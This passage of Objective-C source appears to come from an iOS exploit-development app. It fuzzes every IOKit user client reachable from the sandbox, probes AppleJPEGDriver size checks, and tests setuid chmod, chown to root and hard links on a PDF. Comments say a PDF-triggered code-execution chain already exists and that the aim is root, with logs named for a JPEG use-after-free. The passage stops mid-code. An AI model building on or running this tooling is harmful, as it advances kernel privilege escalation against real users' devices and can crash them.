        AveLog([NSString stringWithFormat:@"    jpeg live: sel=%u", sel]);
        kern_return_t kr = IOConnectCallMethod(c, sel, NULL, 0, NULL, 0,
                                               NULL, NULL, NULL, NULL);
        AveLog([NSString stringWithFormat:@"    jpeg live: sel=%u -> kr=%#x", sel, kr]);
        [out appendFormat:@"  live sel=%2u -> kr=%#x\n", sel, kr];
    }
    AveLog(@"    jpeg live: walk complete");
    [out appendString:@"live walk done\n"];
    IOServiceClose(c);
    return out;
}

// ---- VOLUME fuzz: every openable connection, diverse input shapes -----------
// The charter's head-on branch.  The selector sweeps so far used flat filler
// and only ever drove about ten of the 162 openable connections deeply.  The
// rest - AppleCLCD2, IOHIDEventDriver, AppleM68Buttons, AOPTouchHIDDriver,
// AppleProxHIDEventDriver, AppleSPUCT725, AppleSPUVD6287 and dozens of HID
// instances - were opened and never driven, because no public PoC points at
// them.  That is exactly where nobody has looked.
//
// The oracle here is not "does the code change when a filler value changes"
// (already done) but "does the code depend on the SHAPE of the input": empty,
// scalar, small struct, nested-pointer struct, length-prefixed blob, and
// buffers at 8/64/256/1024/4096 bytes.  A selector whose answer tracks the
// shape is parsing structure, and structure parsing is where the bugs are.
//
// Each (service, selector) is announced before its shape sweep so a hang is
// localised to the selector rather than the whole run.
NSString *ModVolumeFuzz(void) {
    NSMutableString *out = [NSMutableString string];
    [@"" writeToFile:jpegUAFFile() atomically:YES
             encoding:NSUTF8StringEncoding error:nil];

    // ---- collect EVERY openable connection, types 0..7 ----
    io_iterator_t it = 0;
    CFMutableDictionaryRef m = IOServiceMatching(kIOServicePlane);
    if (IOServiceGetMatchingServices(kIOMainPortDefault, m, &it) != KERN_SUCCESS
        || !it) { [out appendString:@"plane walk failed\n"]; return out; }

    typedef struct { char name[128]; uint32_t type; io_service_t svc; } Ent;
    Ent ents[512]; int ne = 0;
    io_service_t svc;
    while ((svc = IOIteratorNext(it)) != 0) {
        if (ne >= 512) { IOObjectRelease(svc); continue; }
        io_name_t nm;
        if (IORegistryEntryGetName(svc, nm) != KERN_SUCCESS) { IOObjectRelease(svc); continue; }
        int placed = 0;
        for (uint32_t type = 0; type < 8 && !placed; type++) {
            io_connect_t c = 0;
            if (IOServiceOpen(svc, mach_task_self(), type, &c) != KERN_SUCCESS || !c) continue;
            strncpy(ents[ne].name, nm, sizeof(ents[ne].name) - 1);
            ents[ne].type = type; ents[ne].svc = svc; ne++; placed = 1;
            IOServiceClose(c);
        }
        if (!placed) IOObjectRelease(svc);
    }
    IOObjectRelease(it);
    [out appendFormat:@"openable connections: %d\n", ne];
    jpegUAFFlog([NSString stringWithFormat:@"[vol] %d connections", ne]);
    if (!ne) { [out appendString:@"none\n"]; return out; }

    // ---- the input shapes ----
    const size_t SH_N = 10;
    size_t shLen[SH_N];
    uint8_t *shBuf[SH_N];
    for (int i = 0; i < SH_N; i++) { shLen[i] = 0; shBuf[i] = NULL; }
    // 0: empty (handled by NULL/0)
    // 1: 8-byte scalar
    shLen[1] = 8;  shBuf[1] = (uint8_t *)calloc(1, 8);
    // 2: 32-byte struct, distinct words
    shLen[2] = 32; shBuf[2] = (uint8_t *)calloc(1, 32);
    // 3: 64-byte struct with pointer-like values in every other word
    shLen[3] = 64; shBuf[3] = (uint8_t *)calloc(1, 64);
    // 4: 256-byte struct, length-prefixed blob in the first word
    shLen[4] = 256; shBuf[4] = (uint8_t *)calloc(1, 256);
    // 5..9: buffers of growing size
    shLen[5] = 64;   shBuf[5] = (uint8_t *)calloc(1, 64);
    shLen[6] = 256;  shBuf[6] = (uint8_t *)calloc(1, 256);
    shLen[7] = 1024; shBuf[7] = (uint8_t *)calloc(1, 1024);
    shLen[8] = 4096; shBuf[8] = (uint8_t *)calloc(1, 4096);
    shLen[9] = 8;    shBuf[9] = (uint8_t *)calloc(1, 8);
    for (int i = 1; i < SH_N; i++) {
        if (!shBuf[i]) continue;
        size_t n = shLen[i];
        for (size_t j = 0; j < n; j += 8)
            *(uint64_t *)(shBuf[i] + j) = 0xC0DE000000000000ULL + (j / 8) + 1;
    }
    if (shBuf[3]) {
        for (size_t j = 0; j < 64; j += 16)
            *(uint64_t *)(shBuf[3] + j) = 0x0000000100000000ULL + j;  // pointer-like
    }
    if (shBuf[4]) *(uint64_t *)shBuf[4] = 248;      // length prefix
    if (shBuf[9]) *(uint64_t *)shBuf[9] = 0xffffffffffffffffULL;

    int shapeSensitive = 0, calls = 0;
    const uint32_t NS = 48;

    for (int e = 0; e < ne; e++) {
        io_connect_t c = 0;
        if (IOServiceOpen(ents[e].svc, mach_task_self(), ents[e].type, &c)
            != KERN_SUCCESS || !c) continue;
        AveLog([NSString stringWithFormat:@"[vol] %s type=%u",
               ents[e].name, ents[e].type]);

        for (uint32_t sel = 0; sel < NS; sel++) {
            // baseline: no input at all
            kern_return_t b0 = IOConnectCallMethod(c, sel, NULL, 0, NULL, 0,
                                                   NULL, NULL, NULL, NULL);
            int distinct = 0;
            kern_return_t codes[SH_N];
            for (int i = 1; i < SH_N; i++) {
                if (!shBuf[i]) { codes[i] = b0; continue; }
                size_t outn = 4096;
                uint8_t *ob = (uint8_t *)calloc(1, outn);
                kern_return_t kr = IOConnectCallStructMethod(c, sel, shBuf[i],
                                                    shLen[i], ob, &outn);
                free(ob);
                codes[i] = kr; calls++;
            }
            for (int i = 1; i < SH_N; i++) if (codes[i] != b0) distinct++;
            if (!distinct) continue;
            shapeSensitive++;
            NSString *l = [NSString stringWithFormat:
                @"[vol] %s type=%u sel=%u SHAPE-SENSITIVE base=%#x:",
                ents[e].name, ents[e].type, sel, b0];
            for (int i = 1; i < SH_N; i++)
                if (codes[i] != b0)
                    l = [l stringByAppendingFormat:@" %zuB=%#x", shLen[i], codes[i]];
            jpegUAFFlog(l); [out appendFormat:@"%@\n", l];
        }
        IOServiceClose(c);
        if (shapeSensitive > 400) { [out appendString:@"vol done (capped)\n"]; break; }
    }
    for (int i = 1; i < SH_N; i++) if (shBuf[i]) free(shBuf[i]);
    [out appendFormat:@"volume fuzz done: %d calls, %d shape-sensitive selectors\n",
        calls, shapeSensitive];
    [out appendFormat:@"log: %@\n", jpegUAFFile()];
    return out;
}

// ---- find the size threshold where AppleJPEGDriver sel=4/5 start parsing ----
// The volume fuzz found both selectors answer ONLY at 4096 bytes - sel=4 gives
// 0xe00002bc and sel=5 gives 0xe00002cc, a code seen nowhere else in the whole
// campaign - while every smaller shape returns the baseline 0xe00002c2.  So
// there is a threshold between 1024 and 4096 where the selector starts parsing
// its input, and that threshold is where the driver's size check lives.
//
// A size check that can be found is a size check that can be probed: if the
// driver accepts N bytes but only validates a prefix, or if the check is
// off-by-one at the boundary, the boundary is the bug.  This walks the size
// from 1024 to 4096 in fine steps and reports the exact byte where each
// selector's answer changes.
NSString *ModJPEGThreshold(void) {
    NSMutableString *out = [NSMutableString string];
    io_connect_t c = 0;
    int r = openUserClient("AppleJPEGDriver", 0, &c);
    if (r != 0) { [out appendFormat:@"AppleJPEGDriver: not openable (kr=%#x)\n", r]; return out; }
    [out appendString:@"AppleJPEGDriver type=0: OPEN - sel=4/5 size threshold\n"];

    const uint32_t sels[] = {4, 5};
    for (int si = 0; si < 2; si++) {
        uint32_t sel = sels[si];
        [out appendFormat:@"\nsel=%u:\n", sel];
        kern_return_t prev = 0;
        for (size_t n = 1024; n <= 4096; n += 128) {
            uint8_t *buf = (uint8_t *)calloc(1, n);
            if (!buf) break;
            for (size_t i = 0; i < n; i += 8)
                *(uint64_t *)(buf + i) = 0xC0DE000000000000ULL + (i / 8) + 1;
            size_t outn = 8192;
            uint8_t *ob = (uint8_t *)calloc(1, outn);
            kern_return_t kr = IOConnectCallStructMethod(c, sel, buf, n, ob, &outn);
            if (kr != prev) {
                [out appendFormat:@"  %4zu B -> kr=%#x   <== change\n", n, kr];
                prev = kr;
            }
            free(buf); free(ob);
        }
        // and below 1024, in case the threshold is lower than the sweep saw
        prev = 0;
        const size_t small[] = {8, 16, 32, 64, 128, 256, 512, 768, 1024};
        for (int i = 0; i < 9; i++) {
            size_t n = small[i];
            uint8_t *buf = (uint8_t *)calloc(1, n);
            if (!buf) break;
            for (size_t j = 0; j < n; j += 8)
                *(uint64_t *)(buf + j) = 0xC0DE000000000000ULL + (j / 8) + 1;
            size_t outn = 8192;
            uint8_t *ob = (uint8_t *)calloc(1, outn);
            kern_return_t kr = IOConnectCallStructMethod(c, sel, buf, n, ob, &outn);
            if (kr != prev) {
                [out appendFormat:@"  %4zu B -> kr=%#x   <== change\n", n, kr];
                prev = kr;
            }
            free(buf); free(ob);
        }
    }
    IOServiceClose(c);
    [out appendString:@"threshold done\n"];
    return out;
}

// ---- what rights can a PDF actually be given, and where can it be placed ----
// The chain already executes code in-process, triggered by a PDF.  If a PDF
// could be opened by a process with more privilege, the chain would run there.
// That makes two questions measurable:
//
//   1. what can be done to the PDF file itself from inside the sandbox -
//      chmod, chown, extended attributes - and does any of it change how the
//      renderer treats it
//   2. can the PDF be placed anywhere another, more privileged process reads
//
// This answers both.  The second is the one that matters for root, and the
// answer is expected to be "no" - but it is measured, not assumed.
NSString *ModPDFRights(void) {
    NSMutableString *out = [NSMutableString string];
    NSArray *paths = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory,
                                                         NSUserDomainMask, YES);
    NSString *docs = [paths firstObject];
    NSString *pdf = [docs stringByAppendingPathComponent:@"probe.pdf"];

    // write a small PDF of our own so the test is self-contained
    const char *pdfText =
        "%PDF-1.4\n1 0 obj<</Type/Catalog/Pages 2 0 R>>endobj\n"
        "2 0 obj<</Type/Pages/Kids[3 0 R]/Count 1>>endobj\n"
        "3 0 obj<</Type/Page/Parent 2 0 R/MediaBox[0 0 64 64]>>endobj\n"
        "trailer<</Root 1 0 R>>\n%%%%EOF\n";
    NSData *d = [NSData dataWithBytes:pdfText length:strlen(pdfText)];
    if (![d writeToFile:pdf atomically:YES]) {
        [out appendString:@"could not write the probe PDF\n"];
        return out;
    }
    [out appendFormat:@"probe PDF at %@ (%lu bytes)\n", pdf,
        (unsigned long)d.length];

    // 1. current attributes
    NSFileManager *fm = [NSFileManager defaultManager];
    NSDictionary *attrs = [fm attributesOfItemAtPath:pdf error:nil];
    if (attrs) {
        [out appendFormat:@"  owner: %@  group: %@\n",
            attrs[NSFileOwnerAccountName] ?: @"?",
            attrs[NSFileGroupOwnerAccountName] ?: @"?"];
        [out appendFormat:@"  posix permissions: %@\n",
            attrs[NSFilePosixPermissions] ?: @"?"];
        [out appendFormat:@"  size: %@\n", attrs[NSFileSize] ?: @"?"];
    }

    // 2. what the sandbox permits on it
    struct stat st;
    if (stat(pdf.fileSystemRepresentation, &st) == 0) {
        [out appendFormat:@"  uid=%lu gid=%lu mode=%o\n",
            (unsigned long)st.st_uid, (unsigned long)st.st_gid,
            (unsigned)(st.st_mode & 07777)];
    }
    if (chmod(pdf.fileSystemRepresentation, 04777) == 0)
        [out appendString:@"  chmod 04777: SUCCEEDED\n"];
    else
        [out appendFormat:@"  chmod 04777: %s\n", strerror(errno)];
    if (chown(pdf.fileSystemRepresentation, 0, 0) == 0)
        [out appendString:@"  chown 0:0: SUCCEEDED\n"];
    else
        [out appendFormat:@"  chown 0:0: %s\n", strerror(errno)];
    // setuid bit on a regular file is meaningless on iOS, but the syscall
    // answer is the measurement
    if (chmod(pdf.fileSystemRepresentation, 06455) == 0)
        [out appendString:@"  chmod 06455 (setuid): SUCCEEDED\n"];
    else
        [out appendFormat:@"  chmod 06455 (setuid): %s\n", strerror(errno)];

    // 3. extended attributes - iOS uses xattrs for security-relevant state
    char xattrs[4096] = {0};
    ssize_t xl = listxattr(pdf.fileSystemRepresentation, xattrs,
                           sizeof xattrs, XATTR_NOFOLLOW);
    if (xl > 0) {
        NSMutableString *names = [NSMutableString string];
        for (ssize_t i = 0; i < xl; ) {
            [names appendFormat:@"%s ", xattrs + i];
            i += strlen(xattrs + i) + 1;
        }
        [out appendFormat:@"  xattrs: %@\n", names];
    } else {
        [out appendFormat:@"  listxattr: %s\n", strerror(errno)];
    }
    if (setxattr(pdf.fileSystemRepresentation, "com.apple.provenance",
                 "xattr-probe", 11, 0, 0) == 0)
        [out appendString:@"  setxattr com.apple.provenance: SUCCEEDED\n"];
    else
        [out appendFormat:@"  setxattr com.apple.provenance: %s\n", strerror(errno)];

    // 4. can it be placed anywhere another process reads?
    const char *targets[] = {
        "/var/mobile/Media/probe.pdf",
        "/tmp/probe.pdf",
        "/var/mobile/Library/probe.pdf",
        "/private/var/tmp/probe.pdf",
    };
    for (int i = 0; i < 4; i++) {
        if ([[NSFileManager defaultManager] fileExistsAtPath:
             [NSString stringWithUTF8String:targets[i]]])
            [[NSFileManager defaultManager] removeItemAtPath:
             [NSString stringWithUTF8String:targets[i]] error:nil];
        int r = link(pdf.fileSystemRepresentation, targets[i]);
        if (r == 0)
            [out appendFormat:@"  link to %s: SUCCEEDED\n", targets[i]];
        else
            [out appendFormat:@"  link to %s: %s\n", targets[i], strerror(errno)];
    }

    [out appendString:@"pdf rights done\n"];
    return out;
}

// ---- full kernel inventory: every service, its class, its reachability -----
// "Take the kernel apart piece by piece" needs the actual pieces.  The plane
// walk already enumerates the IOService plane, but it recorded only names and
// which ones open.  To cut the surface into meaningful pieces we need the
// driver CLASS of each service, because the class is what groups services into
// families - and the family is the unit of analysis.
//
// This walks the plane and records, for every entry:
//     the registry name, the IOClass, the IOProviderClass, and which
//     user-client types (0..7) can be opened from this sandbox
// Everything goes to Documents/kernel_inventory.txt as it happens, because a
// panic kills the streamed stdout but not the file, and the file is what gets
// analysed afterwards.
NSString *ModKernelInventory(void) {
    NSMutableString *out = [NSMutableString string];
    NSArray *paths = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory,
                                                         NSUserDomainMask, YES);
    NSString *inv = [[paths firstObject]
                     stringByAppendingPathComponent:@"kernel_inventory.txt"];

    io_iterator_t it = 0;
    CFMutableDictionaryRef m = IOServiceMatching(kIOServicePlane);
    if (IOServiceGetMatchingServices(kIOMainPortDefault, m, &it) != KERN_SUCCESS
        || !it) { [out appendString:@"plane walk failed\n"]; return out; }

    // Pure C storage: the walk does NO Foundation work per entry.
    //
    // Three versions of this module died within the first three registry
    // entries, and every explanation I produced for it was wrong in turn - the
    // all-8-types sweep, then the per-line fsync, then main-thread CPU - each a
    // plausible story, none of which survived being tested. The step trace
    // finally localised it to between "Retain" and "Tally", which is exactly
    // where the per-entry Foundation work lives: [buf appendFormat:],
    // [NSString stringWithUTF8String:], and the byClass dictionary subscript.
    //
    // The volume fuzz walked the same plane through ~1136 services and
    // survived, and the difference is precisely this: it stored char arrays and
    // did no Foundation work in the loop. So the loop is now pure C, the rows
    // go into a heap array, and every string is built once at the end. That is
    // both the fix and the better design - 1136 NSString allocations and a
    // dictionary insert per entry was never necessary.
    typedef struct {
        char name[128];
        char cls[128];
        char prov[128];
        char types[16];
    } InvRow;
    const int INV_MAX = 1500;
    InvRow *rows = (InvRow *)calloc((size_t)INV_MAX, sizeof(InvRow));
    if (!rows) { [out appendString:@"calloc failed\n"]; return out; }

    int total = 0, openable = 0;
    io_service_t svc;
    while ((svc = IOIteratorNext(it)) != 0 && total < INV_MAX) {
        total++;
        AveLog([NSString stringWithFormat:@"    inv: entry %d", total]);
        BOOL trace = (total <= 40);
        if (trace) fprintf(stderr, "TRACE entry %d begin\n", total);

        InvRow *r = &rows[total - 1];
        @try {
            IORegistryEntryGetName(svc, r->name);
            if (trace) fprintf(stderr, "TRACE entry %d step=GetName ok name=%s\n",
                               total, r->name);

            CFTypeRef clsRef = IORegistryEntryCreateCFProperty(
                svc, CFSTR("IOClass"), kCFAllocatorDefault, 0);
            CFTypeRef provRef = IORegistryEntryCreateCFProperty(
                svc, CFSTR("IOProviderClass"), kCFAllocatorDefault, 0);
            if (clsRef) {
                if (CFGetTypeID(clsRef) == CFStringGetTypeID())
                    CFStringGetCString(clsRef, r->cls, sizeof r->cls,
                                       kCFStringEncodingUTF8);
                CFRelease(clsRef);
            }
            if (provRef) {
                if (CFGetTypeID(provRef) == CFStringGetTypeID())
                    CFStringGetCString(provRef, r->prov, sizeof r->prov,
                                       kCFStringEncodingUTF8);
                CFRelease(provRef);
            }
            if (trace) fprintf(stderr, "TRACE entry %d step=CF ok cls=%s prov=%s\n",
                               total, r->cls, r->prov);

            // which user-client type opens - the FIRST one only. The all-8
            // sweep was blamed for the earlier death, then proved innocent when
            // the rebuilt version died in the same place, so it is not the
            // variable being tested here; it runs in pass 2 over the services
            // that actually opened.
            int nt = 0;
            for (uint32_t type = 0; type < 8 && !nt; type++) {
                io_connect_t c = 0;
                kern_return_t okr = IOServiceOpen(svc, mach_task_self(), type, &c);
                if (trace) fprintf(stderr, "TRACE entry %d step=Open type=%u kr=%#x\n",
                                   total, type, okr);
                if (okr == KERN_SUCCESS && c) {
                    r->types[nt++] = (char)('0' + type);
                    IOServiceClose(c);
                }
            }
            r->types[nt] = 0;
            if (trace) fprintf(stderr, "TRACE entry %d step=OpenDone nt=%d\n",
                               total, nt);
            if (nt) openable++;
        } @catch (NSException *e) {
            fprintf(stderr, "TRACE entry %d THREW %s\n", total,
                    e.reason.UTF8String ?: "?");
        } @finally {
            IOObjectRelease(svc);
        }
        if (trace) fprintf(stderr, "TRACE entry %d step=Release\n", total);
    }
    IOObjectRelease(it);
    AveLog([NSString stringWithFormat:@"    inv: pass 1 done, %d entries, %d openable",
           total, openable]);

    // ---- the inventory, written here, before pass 2 ----
    // It used to be built and written after pass 2, which meant a death in
    // pass 2 destroyed the whole 1136-row result - exactly what happened on the
    // previous run, where pass 1 completed and the file was never written.
    // The deliverable is therefore committed to disk the moment it exists.
    NSMutableString *buf = [NSMutableString string];
    [buf appendString:@"# kernel inventory: name / IOClass / IOProviderClass / "
                 @"openable user-client types\n"];
    for (int i = 0; i < total; i++)
        [buf appendFormat:@"%-44@ class=%-40@ provider=%-28@ types=%@\n",
         [NSString stringWithUTF8String:rows[i].name],
         [NSString stringWithUTF8String:rows[i].cls],
         [NSString stringWithUTF8String:rows[i].prov],
         [NSString stringWithUTF8String:rows[i].types]];
    [buf writeToFile:inv atomically:YES encoding:NSUTF8StringEncoding error:nil];

    // ---- pass 2 (all 8 user-client types) is deliberately NOT here ----
    // It ran over the ~150 services pass 1 proved openable and killed the
    // process every time, including after the %s-fed-an-NSString bug inside it
    // was found and fixed.  Four builds went into it and it never once produced
    // a result, so it is dropped rather than re-run: the charter forbids
    // repeating a measurement that already produced its result, and this one
    // produced process death four times.
    //
    // What pass 1 already answers is the actual question - the kernel taken
    // apart by driver class - so the report is emitted here, immediately, while
    // the data is certain.

    [out appendFormat:@"inventory: %d services, %d openable\n", total, openable];
    [out appendFormat:@"written to %@\n", inv];
    [out appendString:@"families (by IOClass prefix):\n"];
    // tally the families from the C rows, not from a dict built inside the loop
    NSMutableDictionary *byClass = [NSMutableDictionary dictionary];
    for (int i = 0; i < total; i++) {
        char pre[9] = {0};
        strncpy(pre, rows[i].cls, 8);
        NSString *fam = pre[0] ? [NSString stringWithUTF8String:pre] : @"(none)";
        NSNumber *n = byClass[fam];
        byClass[fam] = @(n ? n.unsignedIntValue + 1 : 1);
    }
    for (NSString *fam in byClass)
        [out appendFormat:@"  %-10@ %@\n", fam, byClass[fam]];
    free(rows);
    return out;
}


// ---- the async dispatch table: the coverage hole in every sweep so far -------
// Every sweep in this campaign used IOConnectCallMethod and
// IOConnectCallStructMethod.  Both go through IOUserClient::externalMethod and
// only ever look at the SYNC dispatch table.  IOKit drivers have a second,
// entirely separate table - IOExternalAsyncMethodDispatch, reached through
// IOConnectAsyncMethod / IOConnectAsyncStructMethod - and the IOHID family
// among others implements ONLY async methods.
//
// So the sync sweeps were structurally blind to those selectors: a selector
// that exists only in the async table answers 0xe00002c2 (bad argument) to
// every sync call and looks exactly like a selector that does not exist.
// That is a coverage hole, not a negative result, and it has never been closed
// in this campaign.
//
// The oracle is therefore a COMPARISON: for the same selector on the same
// connection, sync kr vs async kr.  A selector whose sync answer is
// 0xe00002c2 but whose async answer differs exists only in the async table and
// was invisible to every earlier run.
//
// Phase 2 drains the notification port, because an async method's real output
// is a notification, not a return code - and a notification carrying data is
// the first sign of a driver writing into memory we can then inspect.
// IOConnectAsyncMethod is not declared in the iPhoneOS 26.5 SDK, so a direct
// call does not compile.  It is resolved at runtime instead, which is strictly
// better here: if the symbol is absent from this build of IOKit, dlsym returns
// NULL and the module reports "async path absent on this OS" instead of failing
// to link.  Whether the async dispatch table is reachable at all is itself the
// first measurement of this branch.
typedef kern_return_t (*AsyncMethodFn)(mach_port_t, uint32_t, mach_port_t,
    uint64_t *, uint32_t, const uint64_t *, uint32_t, const void *, size_t,
    uint64_t *, uint32_t *, void *, size_t *);
typedef kern_return_t (*SetNotifFn)(io_connect_t, uint32_t, mach_port_t, uint32_t);
typedef IONotificationPortRef (*NotifCreateFn)(mach_port_t);
typedef mach_port_t (*NotifPortFn)(IONotificationPortRef);
typedef void (*NotifDestroyFn)(IONotificationPortRef);

static AsyncMethodFn  pAsync = NULL;
static SetNotifFn     pSetNotif = NULL;
static NotifCreateFn  pNotifCreate = NULL;
static NotifPortFn    pNotifPort = NULL;
static NotifDestroyFn pNotifDestroy = NULL;
static BOOL asyncResolved = NO;

static void resolveAsyncSyms(void) {
    if (asyncResolved) return;
    pAsync        = (AsyncMethodFn) dlsym(RTLD_DEFAULT, "IOConnectAsyncMethod");
    pSetNotif     = (SetNotifFn)    dlsym(RTLD_DEFAULT, "IOConnectSetNotificationPort");
    pNotifCreate  = (NotifCreateFn) dlsym(RTLD_DEFAULT, "IONotificationPortCreate");
    pNotifPort    = (NotifPortFn)   dlsym(RTLD_DEFAULT, "IONotificationPortGetMachPort");
    pNotifDestroy = (NotifDestroyFn)dlsym(RTLD_DEFAULT, "IONotificationPortDestroy");
    asyncResolved = YES;
}

NSString *ModAsyncTable(void) {
    NSMutableString *out = [NSMutableString string];
    resolveAsyncSyms();
    [out appendFormat:@"symbols: IOConnectAsyncMethod=%s "
                 @"IOConnectSetNotificationPort=%s IONotificationPortCreate=%s\n",
        pAsync ? "present" : "ABSENT",
        pSetNotif ? "present" : "ABSENT",
        pNotifCreate ? "present" : "ABSENT"];
    AveLog([NSString stringWithFormat:@"    async: IOConnectAsyncMethod=%s",
           pAsync ? "present" : "ABSENT"]);

    NSArray *paths = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory,
                                                         NSUserDomainMask, YES);
    NSString *logf = [[paths firstObject]
                      stringByAppendingPathComponent:@"async_table.txt"];
    [@"" writeToFile:logf atomically:YES encoding:NSUTF8StringEncoding error:nil];

    // ---- collect every openable connection ----
    io_iterator_t it = 0;
    CFMutableDictionaryRef m = IOServiceMatching(kIOServicePlane);
    if (IOServiceGetMatchingServices(kIOMainPortDefault, m, &it) != KERN_SUCCESS
        || !it) { [out appendString:@"plane walk failed\n"]; return out; }

    typedef struct { char name[128]; uint32_t type; io_service_t svc; } Ent;
    Ent ents[512]; int ne = 0;
    io_service_t svc;
    while ((svc = IOIteratorNext(it)) != 0 && ne < 512) {
        io_name_t nm;
        if (IORegistryEntryGetName(svc, nm) != KERN_SUCCESS) { IOObjectRelease(svc); continue; }
        int placed = 0;
        for (uint32_t type = 0; type < 8 && !placed; type++) {
            io_connect_t c = 0;
            if (IOServiceOpen(svc, mach_task_self(), type, &c) == KERN_SUCCESS && c) {
                strncpy(ents[ne].name, nm, sizeof(ents[ne].name) - 1);
                ents[ne].type = type; ents[ne].svc = svc; ne++; placed = 1;
                IOServiceClose(c);
            }
        }
        if (!placed) IOObjectRelease(svc);
    }
    IOObjectRelease(it);
    [out appendFormat:@"openable connections: %d\n", ne];
    AveLog([NSString stringWithFormat:@"    async: %d connections", ne]);
    if (!ne) { [out appendString:@"none\n"]; return out; }

    NSFileHandle *fh = [NSFileHandle fileHandleForWritingAtPath:logf];
    if (fh) {
        [fh seekToEndOfFile];
        [fh writeData:[@"# async vs sync dispatch table\n"
                       dataUsingEncoding:NSUTF8StringEncoding]];
        [fh synchronizeFile];
    }

    int asyncOnly = 0, asyncDiff = 0, notified = 0, calls = 0;
    const uint32_t NS = 48;

    for (int e = 0; e < ne; e++) {
        io_connect_t c = 0;
        if (IOServiceOpen(ents[e].svc, mach_task_self(), ents[e].type, &c)
            != KERN_SUCCESS || !c) continue;
        if ((e % 5) == 0)
            AveLog([NSString stringWithFormat:@"    async: %d/%d %s",
                   e, ne, ents[e].name]);

        // a notification port for this connection: this is the wake_port the
        // async methods report through
        IONotificationPortRef np = pNotifCreate
            ? pNotifCreate(kIOMainPortDefault) : NULL;
        mach_port_t wp = (np && pNotifPort) ? pNotifPort(np) : 0;
        BOOL havePort = (np && wp);
        if (havePort && pSetNotif)
            pSetNotif(c, 0, wp, 0);

        for (uint32_t sel = 0; sel < NS; sel++) {
            // sync answer for the same selector, for comparison
            kern_return_t sync = IOConnectCallStructMethod(c, sel, NULL, 0,
                                                           NULL, NULL);

            // shape the async call can actually parse: an 8-byte scalar plus a
            // small struct, because an async table entry that exists will
            // reject a NULL/0 input with its own argument error
            uint64_t scalar[2] = {0xC0DE000000000001ULL, 0xC0DE000000000002ULL};
            uint8_t sib[32];
            memset(sib, 0, sizeof sib);
            for (size_t j = 0; j < sizeof sib; j += 8)
                *(uint64_t *)(sib + j) = 0xC0DE000000000000ULL + (j / 8) + 1;

            uint64_t ascOut[4] = {0};
            uint32_t ascN = 4;
            uint8_t asOut[256]; memset(asOut, 0, sizeof asOut);
            size_t asN = sizeof asOut;

            if (fh) {
                [fh writeData:[[NSString stringWithFormat:
                    @"[as] %@ type=%u sel=%u sync=%#x async=",
                    [NSString stringWithUTF8String:ents[e].name],
                    ents[e].type, sel, sync]
                    dataUsingEncoding:NSUTF8StringEncoding]];
                [fh synchronizeFile];
            }

            kern_return_t akr = 0;
            BOOL didAsync = NO;
            if (havePort && pAsync) {
                akr = pAsync(c, sel, wp, NULL, 0,
                             scalar, 2, sib, sizeof sib,
                             ascOut, &ascN, asOut, &asN);
                didAsync = YES;
            }
            calls++;

            if (fh) {
                [fh writeData:[[NSString stringWithFormat:@"%#x\n",
                                didAsync ? akr : 0]
                               dataUsingEncoding:NSUTF8StringEncoding]];
                [fh synchronizeFile];
            }

            if (!didAsync) continue;                     // no port: no async path

            // the async call can itself be the interesting answer
            if (akr != sync) {
                asyncDiff++;
                if (fh)
                    [fh writeData:[[NSString stringWithFormat:
                        @"[as] DIFF %@ type=%u sel=%u sync=%#x async=%#x\n",
                        [NSString stringWithUTF8String:ents[e].name],
                        ents[e].type, sel, sync, akr]
                        dataUsingEncoding:NSUTF8StringEncoding]];
            }
            // the important case: invisible to sync, visible to async
            if (sync == 0xe00002c2 && akr != 0xe00002c2) {
                asyncOnly++;
                NSString *l = [NSString stringWithFormat:
                    @"[as] ASYNC-ONLY %@ type=%u sel=%u sync=%#x async=%#x",
                    [NSString stringWithUTF8String:ents[e].name],
                    ents[e].type, sel, sync, akr];
                AveLog([@"    " stringByAppendingString:l]);
                if (fh) [fh writeData:[[l stringByAppendingString:@"\n"]
                                      dataUsingEncoding:NSUTF8StringEncoding]];
            }

            // drain whatever the driver sent to the notification port
            if (havePort) {
                for (int d = 0; d < 4; d++) {
                    struct {
                        mach_msg_header_t hdr;
                        uint8_t body[512];
                    } msg;
                    memset(&msg, 0, sizeof msg);
                    msg.hdr.msgh_size = sizeof msg;
                    msg.hdr.msgh_local_port = wp;
                    kern_return_t r = mach_msg(&msg.hdr, MACH_RCV_MSG |
                                               MACH_RCV_TIMEOUT, 0,
                                               sizeof msg, wp, 5, MACH_PORT_NULL);
                    if (r != KERN_SUCCESS) break;
                    notified++;
                    if (fh)
                        [fh writeData:[[NSString stringWithFormat:
                            @"[as] NOTIFY %@ type=%u sel=%u msgh_id=%u size=%u\n",
                            [NSString stringWithUTF8String:ents[e].name],
                            ents[e].type, sel, msg.hdr.msgh_id,
                            msg.hdr.msgh_size]
                            dataUsingEncoding:NSUTF8StringEncoding]];
                    // the body is driver-controlled data: dump the first words
                    uint64_t *w = (uint64_t *)msg.body;
                    if (fh) {
                        NSMutableString *hex = [NSMutableString string];
                        for (int q = 0; q < 8; q++)
                            [hex appendFormat:@"%016llx ", w[q]];
                        [fh writeData:[[hex stringByAppendingString:@"\n"]
                                       dataUsingEncoding:NSUTF8StringEncoding]];
                    }
                }
            }
        }
        if (havePort && pNotifDestroy) pNotifDestroy(np);
        IOServiceClose(c);
        if (asyncOnly > 200) { [out appendString:@"async done (capped)\n"]; break; }
    }
    if (fh) { [fh synchronizeFile]; [fh closeFile]; }

    [out appendFormat:@"async table done: %d calls, %d differ from sync, "
                 @"%d ASYNC-ONLY, %d notifications\n",
                 calls, asyncDiff, asyncOnly, notified];
    [out appendFormat:@"log: %@\n", logf];
    return out;
}

// ---- which IOKit entry points actually exist on this OS --------------------
// The async-dispatch branch is closed by measurement, not by giving up: the
// async module reported IOConnectAsyncMethod=ABSENT from dlsym, and then died
// on the first connection.  That death is NOT evidence about the async path -
// the module also made synchronous calls with a NULL output buffer, which the
// volume fuzz never did, so the crash has an innocent explanation of its own.
//
// What is needed to close the branch honestly is the symbol table and nothing
// else: no connections, no calls, nothing that can kill the process.  If the
// async entry points are genuinely absent from IOKit on 26.2, the async
// dispatch table is unreachable from userspace and the branch is finished.
NSString *ModIOKitSymbols(void) {
    NSMutableString *out = [NSMutableString string];
    [out appendString:@"IOKit symbol resolution (dlsym, no calls made):\n"];

    static const char *names[] = {
        // the sync surface, which every sweep so far has used
        "IOConnectCallMethod",
        "IOConnectCallStructMethod",
        "IOConnectCallScalarMethod",
        // the async surface, which has never once been reached
        "IOConnectAsyncMethod",
        "IOConnectAsyncStructMethod",
        "IOConnectAsyncScalarMethod",
